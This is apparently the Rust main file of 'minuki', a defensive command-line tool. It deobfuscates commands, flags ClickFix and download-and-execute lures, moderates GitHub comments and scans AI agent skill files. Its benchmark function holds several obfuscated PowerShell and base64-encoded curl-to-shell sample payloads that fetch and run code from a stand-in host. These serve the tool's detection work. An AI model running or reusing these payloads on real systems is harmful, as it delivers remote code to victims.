#![forbid(unsafe_code)]

mod github;
mod hooks;
mod policy;
mod reputation;
mod skills;
mod update;

use std::env;
use std::io::{self, Read};
use std::path::PathBuf;
use std::process::ExitCode;
use std::time::Instant;

use clap::{Parser, Subcommand, ValueEnum};
use github::{CriticalAction, GithubCheckOptions, print_github_outcome, run_github_check};
use libminuki::{InspectConfig, Report, Severity, inspect, inspect_with_config, is_refused_allowlist_entry};

#[derive(Parser, Debug)]
#[command(
    name = "minuki",
    version,
    about = "Static command deobfuscator and ClickFix / download-and-execute guard"
)]
struct Cli {
    #[command(subcommand)]
    command: Commands,
}

#[derive(Subcommand, Debug)]
enum Commands {
    /// Statically inspect a command string or document
    Check {
        /// Command or text to inspect (omit when using --stdin)
        #[arg(value_name = "TEXT")]
        input: Option<String>,

        /// Read input from stdin
        #[arg(long)]
        stdin: bool,

        /// Inspect as Markdown / comment / email document (extracts code blocks + lure prose)
        #[arg(long)]
        document: bool,

        /// Emit structured JSON report
        #[arg(long)]
        json: bool,

        /// Suppress human-readable output (still sets exit code)
        #[arg(short, long)]
        quiet: bool,

        /// Minimum severity that causes exit code 2
        #[arg(long, value_enum, default_value_t = CliSeverity::High)]
        fail_on: CliSeverity,

        /// Additional HTTPS installer domain(s) to allowlist (repeatable or comma-separated)
        #[arg(long = "allow-domain", value_delimiter = ',')]
        allow_domains: Vec<String>,

        /// Enable Tier 2 Wasm honey-sandbox (requires building with `--features sandbox`)
        #[arg(long)]
        sandbox: bool,

        /// Compatibility no-op (AST unfolding now runs natively in libminuki on stable Rust)
        #[arg(long, hide = true)]
        no_deep: bool,
    },

    /// Inspect a GitHub Actions webhook event and auto-moderate malware replies
    GithubCheck {
        /// GitHub event name (defaults to $GITHUB_EVENT_NAME)
        #[arg(long)]
        event_name: Option<String>,

        /// Path to GitHub webhook event JSON (defaults to $GITHUB_EVENT_PATH)
        #[arg(long)]
        event_path: Option<PathBuf>,

        /// GitHub token for comment deletion / minimization (defaults to $GITHUB_TOKEN)
        #[arg(long)]
        token: Option<String>,

        /// GitHub token with org user-blocking permission (defaults to $MINUKI_BLOCK_TOKEN)
        #[arg(long)]
        block_token: Option<String>,

        /// Override GitHub REST API base URL (defaults to $GITHUB_API_URL or https://api.github.com)
        #[arg(long)]
        api_base: Option<String>,

        /// Override GitHub GraphQL URL (defaults to $GITHUB_GRAPHQL_URL or https://api.github.com/graphql)
        #[arg(long)]
        graphql_url: Option<String>,

        /// Action on Critical comments from non-maintainers: minimize (default) or delete
        #[arg(long, value_enum, default_value_t = CliCriticalAction::Minimize)]
        critical_action: CliCriticalAction,

        /// Opt in to automatic org/user blocking on Critical findings (off by default)
        #[arg(long)]
        block_user: bool,

        /// Explicitly disable automatic org/user blocking on Critical findings (default behavior)
        #[arg(long)]
        no_block: bool,

        /// Also block accounts with CONTRIBUTOR association on Critical findings
        #[arg(long)]
        block_contributors: bool,

        /// Evaluate event and print planned actions without calling GitHub API
        #[arg(long)]
        dry_run: bool,

        /// Emit structured JSON outcome
        #[arg(long)]
        json: bool,

        /// Exit with code 2 when High or Critical finding is detected
        #[arg(long)]
        fail_on_detect: bool,

        /// Skip GitHub REST actor-substance reputation lookups
        #[arg(long)]
        no_reputation: bool,

        /// Additional HTTPS installer domain(s) to allowlist (repeatable or comma-separated)
        #[arg(long = "allow-domain", value_delimiter = ',')]
        allow_domains: Vec<String>,

        /// Enable Tier 2 Wasm honey-sandbox (requires building with `--features sandbox`)
        #[arg(long)]
        sandbox: bool,

        /// Compatibility no-op (AST unfolding now runs natively in libminuki on stable Rust)
        #[arg(long, hide = true)]
        no_deep: bool,
    },

    /// Benchmark static inspection latency across built-in sample payloads
    Bench {
        /// Number of iterations per sample
        #[arg(short, long, default_value_t = 500)]
        iterations: usize,
    },

    /// Print the Enter-key pre-exec shell hook script for a shell
    HookScript {
        /// Target shell
        #[arg(value_enum)]
        shell: hooks::HookShell,

        /// Explicit path or name of the minuki binary to invoke (defaults to `minuki`)
        #[arg(long, default_value = "minuki")]
        bin: String,
    },

    /// Install Enter-key pre-exec shell hooks into user shell profiles (idempotent)
    InstallHooks {
        /// Target shell(s) (defaults to detected installed shells)
        #[arg(long = "shell", value_enum)]
        shells: Vec<hooks::HookShell>,

        /// Explicit path or name of the minuki binary to invoke (defaults to `minuki`)
        #[arg(long, default_value = "minuki")]
        bin: String,

        /// Print planned changes without modifying any profile file
        #[arg(long)]
        dry_run: bool,
    },

    /// Remove Minuki Enter-key shell hooks cleanly from user shell profiles
    UninstallHooks {
        /// Target shell(s) (defaults to all known shells)
        #[arg(long = "shell", value_enum)]
        shells: Vec<hooks::HookShell>,

        /// Print planned removals without modifying any profile file
        #[arg(long)]
        dry_run: bool,
    },

    /// Check for or apply cryptographically signed Minuki releases (Ed25519 + SHA-256)
    Update {
        /// Only check if a newer signed release is available; do not download or modify binaries
        #[arg(long)]
        check: bool,

        /// Emit a desktop notification when an update is available or applied
        #[arg(long)]
        notify: bool,

        /// Pin to a specific release tag (e.g. v0.4.0) instead of querying latest
        #[arg(long)]
        tag: Option<String>,

        /// Allow downgrading to an older signed release (never enabled automatically)
        #[arg(long)]
        allow_downgrade: bool,

        /// Emit structured JSON update outcome
        #[arg(long)]
        json: bool,

        /// Override GitHub repository slug (defaults to tirion-tools/minuki)
        #[arg(long, default_value = "tirion-tools/minuki")]
        repo: String,

        /// Override target binary installation directory
        #[arg(long)]
        install_dir: Option<PathBuf>,
    },

    /// Install a sandboxed weekly update timer (systemd --user on Linux, Task Scheduler on Windows)
    InstallUpdater {
        /// Update mode: check (default, notify-only) or apply (verify + atomic swap + restart guard)
        #[arg(long, value_enum, default_value_t = update::UpdaterMode::Check)]
        mode: update::UpdaterMode,

        /// Explicit path to the minuki binary invoked by the timer
        #[arg(long)]
        bin: Option<String>,

        /// Print planned changes without writing service/task definitions
        #[arg(long)]
        dry_run: bool,
    },

    /// Remove the sandboxed weekly Minuki update timer
    UninstallUpdater {
        /// Print planned removals without modifying services/tasks
        #[arg(long)]
        dry_run: bool,
    },

    /// Scan local AI coding agent skills and rule files (SKILL.md, AGENTS.md, .cursorrules, mcp.json) for LeaderboardCoup / supply-chain malware
    ScanSkills {
        /// Optional file(s) or directory path(s) to scan (defaults to local agent skill folders and repo root)
        #[arg(value_name = "PATH")]
        paths: Vec<PathBuf>,

        /// Emit structured JSON report
        #[arg(long)]
        json: bool,

        /// Enable Tier 2 Wasm honey-sandbox for obfuscated helper scripts (requires `--features sandbox`)
        #[arg(long)]
        sandbox: bool,
    },

    /// Sign release assets into a verifiable Ed25519 manifest (used by release automation)
    #[command(hide = true)]
    SignManifest {
        /// Canonical release tag (e.g. v0.4.0)
        #[arg(long)]
        tag: String,

        /// Directory containing built release assets to hash and sign
        #[arg(long)]
        dir: PathBuf,

        /// Environment variable containing the base64 32-byte Ed25519 signing seed
        #[arg(long, default_value = "MINUKI_RELEASE_SIGNING_KEY")]
        key_env: String,

        /// Key identifier recorded in the signature envelope
        #[arg(long, default_value = "minuki-2026-primary")]
        key_id: String,
    },
}

#[derive(Debug, Clone, Copy, ValueEnum)]
enum CliSeverity {
    Info,
    Low,
    Medium,
    High,
    Critical,
}

impl From<CliSeverity> for Severity {
    fn from(s: CliSeverity) -> Self {
        match s {
            CliSeverity::Info => Severity::Info,
            CliSeverity::Low => Severity::Low,
            CliSeverity::Medium => Severity::Medium,
            CliSeverity::High => Severity::High,
            CliSeverity::Critical => Severity::Critical,
        }
    }
}

#[derive(Debug, Clone, Copy, ValueEnum)]
enum CliCriticalAction {
    Delete,
    Minimize,
}

impl From<CliCriticalAction> for CriticalAction {
    fn from(a: CliCriticalAction) -> Self {
        match a {
            CliCriticalAction::Delete => CriticalAction::Delete,
            CliCriticalAction::Minimize => CriticalAction::Minimize,
        }
    }
}

fn non_empty_env(name: &str) -> Option<String> {
    env::var(name).ok().filter(|s| !s.trim().is_empty())
}

fn main() -> ExitCode {
    let cli = Cli::parse();

    match cli.command {
        Commands::Check {
            input,
            stdin,
            document,
            json,
            quiet,
            fail_on,
            allow_domains,
            sandbox,
            no_deep,
        } => {
            let text = if stdin {
                let mut buf = String::new();
                if let Err(err) = io::stdin().read_to_string(&mut buf) {
                    eprintln!("minuki: failed to read stdin: {err}");
                    return ExitCode::from(1);
                }
                buf
            } else if let Some(s) = input {
                s
            } else {
                eprintln!("minuki: provide a command argument or pass --stdin");
                return ExitCode::from(1);
            };

            let _ = no_deep;
            for dom in &allow_domains {
                if is_refused_allowlist_entry(dom) {
                    eprintln!(
                        "minuki: warning: ignoring allow-domain '{dom}' (shared hosts require a repository/package path prefix, e.g. raw.githubusercontent.com/acme/tool)"
                    );
                }
            }
            let mut cfg = if document {
                InspectConfig::document()
            } else {
                InspectConfig::default()
            };
            cfg.extra_allowlist = allow_domains;
            #[cfg(feature = "sandbox")]
            let report = if sandbox {
                let (r, _) = minuki_sandbox::inspect_with_sandbox(
                    &text,
                    &cfg,
                    &minuki_sandbox::SandboxConfig::default(),
                );
                r
            } else {
                inspect_with_config(&text, &cfg)
            };
            #[cfg(not(feature = "sandbox"))]
            let report = {
                if sandbox {
                    eprintln!(
                        "minuki: warning: --sandbox requested, but this binary was built without `--features sandbox`"
                    );
                }
                inspect_with_config(&text, &cfg)
            };

            if !quiet {
                if json {
                    match serde_json::to_string_pretty(&report) {
                        Ok(s) => println!("{s}"),
                        Err(err) => {
                            eprintln!("minuki: failed to serialize report: {err}");
                            return ExitCode::from(1);
                        }
                    }
                } else {
                    print_human_report(&report);
                }
            }

            let threshold: Severity = fail_on.into();
            if report.is_at_least(threshold) {
                ExitCode::from(2)
            } else {
                ExitCode::SUCCESS
            }
        }

        Commands::GithubCheck {
            event_name,
            event_path,
            token,
            block_token,
            api_base,
            graphql_url,
            critical_action,
            block_user,
            no_block,
            block_contributors,
            dry_run,
            json,
            fail_on_detect,
            no_reputation,
            allow_domains,
            sandbox,
            no_deep,
        } => {
            let _ = no_deep;
            #[cfg(not(feature = "sandbox"))]
            if sandbox {
                eprintln!(
                    "::warning::minuki --sandbox requested, but this binary was built without `--features sandbox`"
                );
            }
            for dom in &allow_domains {
                if is_refused_allowlist_entry(dom) {
                    eprintln!(
                        "::warning::minuki ignoring allow-domain '{dom}': shared hosts require a repository/package path prefix (e.g. raw.githubusercontent.com/acme/tool)"
                    );
                }
            }
            let resolved_event_name = event_name
                .or_else(|| non_empty_env("GITHUB_EVENT_NAME"))
                .unwrap_or_else(|| "issue_comment".to_string());

            let Some(resolved_event_path) =
                event_path.or_else(|| non_empty_env("GITHUB_EVENT_PATH").map(PathBuf::from))
            else {
                eprintln!("minuki: provide --event-path or set GITHUB_EVENT_PATH");
                return ExitCode::from(1);
            };

            let api_base_overridden = api_base.is_some();
            let resolved_api_base = api_base
                .or_else(|| non_empty_env("GITHUB_API_URL"))
                .unwrap_or_else(|| "https://api.github.com".to_string());

            let resolved_graphql_url = graphql_url
                .or_else(|| {
                    if api_base_overridden {
                        None
                    } else {
                        non_empty_env("GITHUB_GRAPHQL_URL")
                    }
                })
                .unwrap_or_else(|| format!("{}/graphql", resolved_api_base.trim_end_matches('/')));

            let opts = GithubCheckOptions {
                event_name: resolved_event_name,
                event_path: resolved_event_path,
                token: token.or_else(|| non_empty_env("GITHUB_TOKEN")),
                block_token: block_token.or_else(|| non_empty_env("MINUKI_BLOCK_TOKEN")),
                api_base: resolved_api_base,
                graphql_url: resolved_graphql_url,
                critical_action: critical_action.into(),
                block_user: block_user && !no_block,
                block_contributors,
                dry_run,
                no_reputation,
                allow_domains,
                sandbox,
                step_summary_path: non_empty_env("GITHUB_STEP_SUMMARY").map(PathBuf::from),
                github_output_path: non_empty_env("GITHUB_OUTPUT").map(PathBuf::from),
            };

            match run_github_check(&opts) {
                Ok(outcome) => {
                    if json {
                        match serde_json::to_string_pretty(&outcome) {
                            Ok(s) => println!("{s}"),
                            Err(err) => {
                                eprintln!("minuki: failed to serialize outcome: {err}");
                                return ExitCode::from(1);
                            }
                        }
                    } else {
                        print_github_outcome(&outcome);
                    }

                    if let Some(exec) = outcome
                        .execution
                        .as_ref()
                        .filter(|e| e.content_moderation_failed())
                    {
                        eprintln!(
                            "minuki: content moderation failed ({})",
                            exec.content_status
                        );
                        return ExitCode::from(1);
                    }

                    if fail_on_detect
                        && outcome
                            .plan
                            .as_ref()
                            .is_some_and(|p| p.effective_severity >= Severity::High)
                    {
                        ExitCode::from(2)
                    } else {
                        ExitCode::SUCCESS
                    }
                }
                Err(err) => {
                    eprintln!("minuki: {err}");
                    ExitCode::from(1)
                }
            }
        }

        Commands::Bench { iterations } => {
            run_bench(iterations.max(1));
            ExitCode::SUCCESS
        }

        Commands::HookScript { shell, bin } => {
            if let Err(err) = hooks::validate_minuki_bin(&bin) {
                eprintln!("minuki: {err}");
                return ExitCode::from(1);
            }
            println!("{}", hooks::render_hook_script(shell, &bin));
            ExitCode::SUCCESS
        }

        Commands::InstallHooks {
            shells,
            bin,
            dry_run,
        } => {
            let Some(home) = hooks::detect_home_dir() else {
                eprintln!("minuki: could not determine home directory (HOME / USERPROFILE unset)");
                return ExitCode::from(1);
            };
            let targets = if shells.is_empty() {
                hooks::detect_installed_shells(&home)
            } else {
                shells
            };
            for sh in targets {
                let path = hooks::default_hook_path(sh, &home);
                match hooks::install_hook_to_path(sh, &path, &bin, dry_run) {
                    Ok(_) => {
                        if dry_run {
                            println!(
                                "[dry-run] would install {} hook into {}",
                                sh.name(),
                                path.display()
                            );
                        } else {
                            println!("Installed {} hook into {}", sh.name(), path.display());
                        }
                    }
                    Err(err) => {
                        eprintln!("minuki: {err}");
                        return ExitCode::from(1);
                    }
                }
            }
            if !dry_run {
                println!("Restart your shell (or source your profile) to activate Enter-key protection.");
            }
            ExitCode::SUCCESS
        }

        Commands::UninstallHooks { shells, dry_run } => {
            let Some(home) = hooks::detect_home_dir() else {
                eprintln!("minuki: could not determine home directory (HOME / USERPROFILE unset)");
                return ExitCode::from(1);
            };
            let targets = if shells.is_empty() {
                vec![
                    hooks::HookShell::Bash,
                    hooks::HookShell::Zsh,
                    hooks::HookShell::Fish,
                    hooks::HookShell::Powershell,
                ]
            } else {
                shells
            };
            for sh in targets {
                let path = hooks::default_hook_path(sh, &home);
                match hooks::uninstall_hook_from_path(&path, dry_run) {
                    Ok(true) => {
                        if dry_run {
                            println!(
                                "[dry-run] would remove {} hook from {}",
                                sh.name(),
                                path.display()
                            );
                        } else {
                            println!("Removed {} hook from {}", sh.name(), path.display());
                        }
                    }
                    Ok(false) => {}
                    Err(err) => {
                        eprintln!("minuki: {err}");
                        return ExitCode::from(1);
                    }
                }
            }
            ExitCode::SUCCESS
        }

        Commands::Update {
            check,
            notify,
            tag,
            allow_downgrade,
            json,
            repo,
            install_dir,
        } => {
            let opts = update::UpdateOptions {
                repo,
                target_tag: tag,
                check_only: check,
                notify,
                allow_downgrade,
                json,
                install_dir,
            };
            match update::run_update(&opts) {
                Ok(outcome) => {
                    if opts.json {
                        match serde_json::to_string_pretty(&outcome) {
                            Ok(s) => println!("{s}"),
                            Err(err) => {
                                eprintln!("minuki: failed to serialize update outcome: {err}");
                                return ExitCode::from(1);
                            }
                        }
                    } else {
                        println!("{}", outcome.message);
                    }
                    ExitCode::SUCCESS
                }
                Err(err) => {
                    eprintln!("minuki update: {err}");
                    ExitCode::from(1)
                }
            }
        }

        Commands::InstallUpdater { mode, bin, dry_run } => {
            let resolved_bin = match bin {
                Some(b) => b,
                None => env::current_exe()
                    .ok()
                    .and_then(|p| p.to_str().map(|s| s.to_string()))
                    .unwrap_or_else(|| "minuki".to_string()),
            };
            match update::install_updater(mode, &resolved_bin, dry_run) {
                Ok(msg) => {
                    println!("{msg}");
                    ExitCode::SUCCESS
                }
                Err(err) => {
                    eprintln!("minuki install-updater: {err}");
                    ExitCode::from(1)
                }
            }
        }

        Commands::UninstallUpdater { dry_run } => match update::uninstall_updater(dry_run) {
            Ok(msg) => {
                println!("{msg}");
                ExitCode::SUCCESS
            }
            Err(err) => {
                eprintln!("minuki uninstall-updater: {err}");
                ExitCode::from(1)
            }
        },

        Commands::ScanSkills {
            paths,
            json,
            sandbox,
        } => {
            let roots = if paths.is_empty() {
                skills::discover_default_skill_roots()
            } else {
                paths
            };
            let report = skills::scan_skill_paths(&roots, sandbox);
            if json {
                match serde_json::to_string_pretty(&report) {
                    Ok(s) => println!("{s}"),
                    Err(err) => {
                        eprintln!("minuki: failed to serialize skill scan report: {err}");
                        return ExitCode::from(1);
                    }
                }
            } else if report.findings.is_empty() {
                println!(
                    "Clean: scanned {} AI agent skill/instruction file(s) across {} root(s); no suspicious skill lures found.",
                    report.files_scanned,
                    report.roots_scanned.len()
                );
            } else {
                println!(
                    "WARNING: found {} suspicious AI agent skill artifact(s) ({} file(s) scanned):",
                    report.findings.len(),
                    report.files_scanned
                );
                for f in &report.findings {
                    println!("  - [{:?} / {:?}] {}", f.severity, f.verdict, f.path);
                    for r in &f.rules {
                        println!("      rule: {r}");
                    }
                }
            }
            if report.has_high_or_critical() {
                ExitCode::from(2)
            } else {
                ExitCode::SUCCESS
            }
        }

        Commands::SignManifest {
            tag,
            dir,
            key_env,
            key_id,
        } => {
            let Some(seed_b64) = non_empty_env(&key_env) else {
                eprintln!("minuki sign-manifest: env var '{key_env}' is unset or empty");
                return ExitCode::from(1);
            };
            match update::sign_release_manifest(&tag, &dir, &seed_b64, &key_id) {
                Ok((mpath, spath, pubkey_b64)) => {
                    println!(
                        "Signed release manifest: {} and {} (pubkey: {})",
                        mpath.display(),
                        spath.display(),
                        pubkey_b64
                    );
                    ExitCode::SUCCESS
                }
                Err(err) => {
                    eprintln!("minuki sign-manifest: {err}");
                    ExitCode::from(1)
                }
            }
        }
    }
}

fn print_human_report(report: &Report) {
    let badge = match report.severity {
        Severity::Critical => "CRITICAL",
        Severity::High => "HIGH",
        Severity::Medium => "MEDIUM",
        Severity::Low => "LOW",
        Severity::Info => "OK",
    };

    println!("[{badge}] {}", report.summary);

    if !report.extracted_urls.is_empty() {
        println!("\nExtracted targets (defanged):");
        for u in &report.extracted_urls {
            println!("  - {} ({:?})", u.defanged, u.classification);
        }
    }

    if !report.obfuscations.is_empty() {
        println!("\nObfuscation detected:");
        for o in &report.obfuscations {
            println!("  - {}", o.label());
        }
    }

    if report.deobfuscated != report.original {
        println!("\nDeobfuscated ({} round(s)):", report.rounds);
        println!("  {}", report.deobfuscated);
    }

    if !report.decoded_payloads.is_empty() {
        println!("\nDecoded Base64 payload(s):");
        for p in &report.decoded_payloads {
            println!("  {p}");
        }
    }

    if !report.findings.is_empty() {
        println!("\nFindings:");
        for f in &report.findings {
            println!("  - [{} / {}] {}", f.rule, f.severity, f.summary);
        }
    }
}

fn run_bench(iterations: usize) {
    let samples = [
        r#"iex (irm ("s{0}log.{1}" -f "ys","example"))"#,
        r#"i`e`x (i`r`m "ht`tp://drop.example/p.ps1")"#,
        r#"echo Y3VybCAtcyBodHRwOi8vZHJvcC5leGFtcGxlL3Iuc2ggfCBzaA== | base64 -d | sh"#,
        r#"curl --proto '=https' --tlsv1.2 -sSf https://sh.rustup.rs | sh"#,
        r#"p^o^w^e^r^s^h^e^l^l -c "i^e^x (i^r^m http://drop.example/p)""#,
        r#"$a="ht"; $b="tp://drop.example/p.ps1"; iex (irm ($a + $b))"#,
        r#"Get-Process | Where-Object { $_.CPU -gt 10 } | Format-Table -AutoSize"#,
    ];

    let mut timings_us = Vec::with_capacity(samples.len() * iterations);
    for _ in 0..iterations {
        for sample in &samples {
            let start = Instant::now();
            let report = inspect(sample);
            std::hint::black_box(report);
            timings_us.push(start.elapsed().as_secs_f64() * 1_000_000.0);
        }
    }

    timings_us.sort_by(|a, b| a.total_cmp(b));
    let n = timings_us.len();
    let p50 = timings_us[n / 2];
    let p95 = timings_us[(n * 95) / 100];
    let p99 = timings_us[(n * 99) / 100];
    let max = timings_us[n - 1];

    println!("Benchmarked {n} inspections across {} samples:", samples.len());
    println!("  p50: {p50:.1} us");
    println!("  p95: {p95:.1} us");
    println!("  p99: {p99:.1} us");
    println!("  max: {max:.1} us");
}
